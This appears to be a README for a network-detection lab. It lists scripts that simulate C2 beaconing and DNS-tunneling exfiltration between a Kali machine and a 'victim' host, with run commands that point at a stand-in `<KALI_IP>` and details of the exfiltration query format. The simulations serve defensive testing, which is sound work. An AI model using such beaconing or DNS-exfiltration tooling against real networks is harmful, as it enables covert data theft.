# Phase 6 simulations (C2 beaconing, DNS tunneling)

**Lab simulations only.** Random data, no file is read, nothing received is executed,
only the IP given on the command line is contacted, every run is time/size bounded.
No service, cron or timer: start by hand, stop with Ctrl+C or let it end.

| File | Where | Run |
|---|---|---|
| `kali/c2_listener.py` | Kali `~/lab/` | `python3 ~/lab/c2_listener.py` (0.0.0.0:8080, answers `{"cmd":"sleep"}`, log `~/lab/c2_listener.log`) |
| `kali/dns_server.py` | Kali `~/lab/` | `sudo python3 ~/lab/dns_server.py` (0.0.0.0:53/udp; `*.ndr-lab.test` → A 127.0.0.1 TTL 0, else NXDOMAIN; reassembles + base32-decodes the chunks, `SUMMARY` line with bytes/sha256; log `~/lab/dns_server.log`). `sudo` chosen over `setcap` on python3 (which would give every python process the capability). |
| `victim/beacon.py` | victim `/opt/ndr-sim/` (root, 755) | `/opt/ndr-sim/beacon.py --target <KALI_IP> [--port 8080 --interval 10 --jitter 1 --duration 300]` (max 1800 s) |
| `victim/dns_exfil.py` | victim `/opt/ndr-sim/` (root, 755) | `/opt/ndr-sim/dns_exfil.py --server <KALI_IP> [--domain exfil.ndr-lab.test --size 4096 --rate 5]` |

Notes
- Kali sees the beacon / DNS source as 192.168.85.87 (outbound NAT); the Sensor (VMnet2, before NAT) sees 192.168.217.129.
- Query form: `<seq>-<50 base32 chars>.exfil.ndr-lab.test` (label ≤ 54 chars, entropy ≈ 4.5 bit/char).
- `dns_exfil.py` uses ONE UDP socket for the whole run, i.e. a single pf state. Blocking the destination
  only stops it once that state is killed (the response script does that).
- Don't `pkill -f dns_exfil.py` inside an `ssh victim '...'` command line: the pattern matches the remote shell itself.
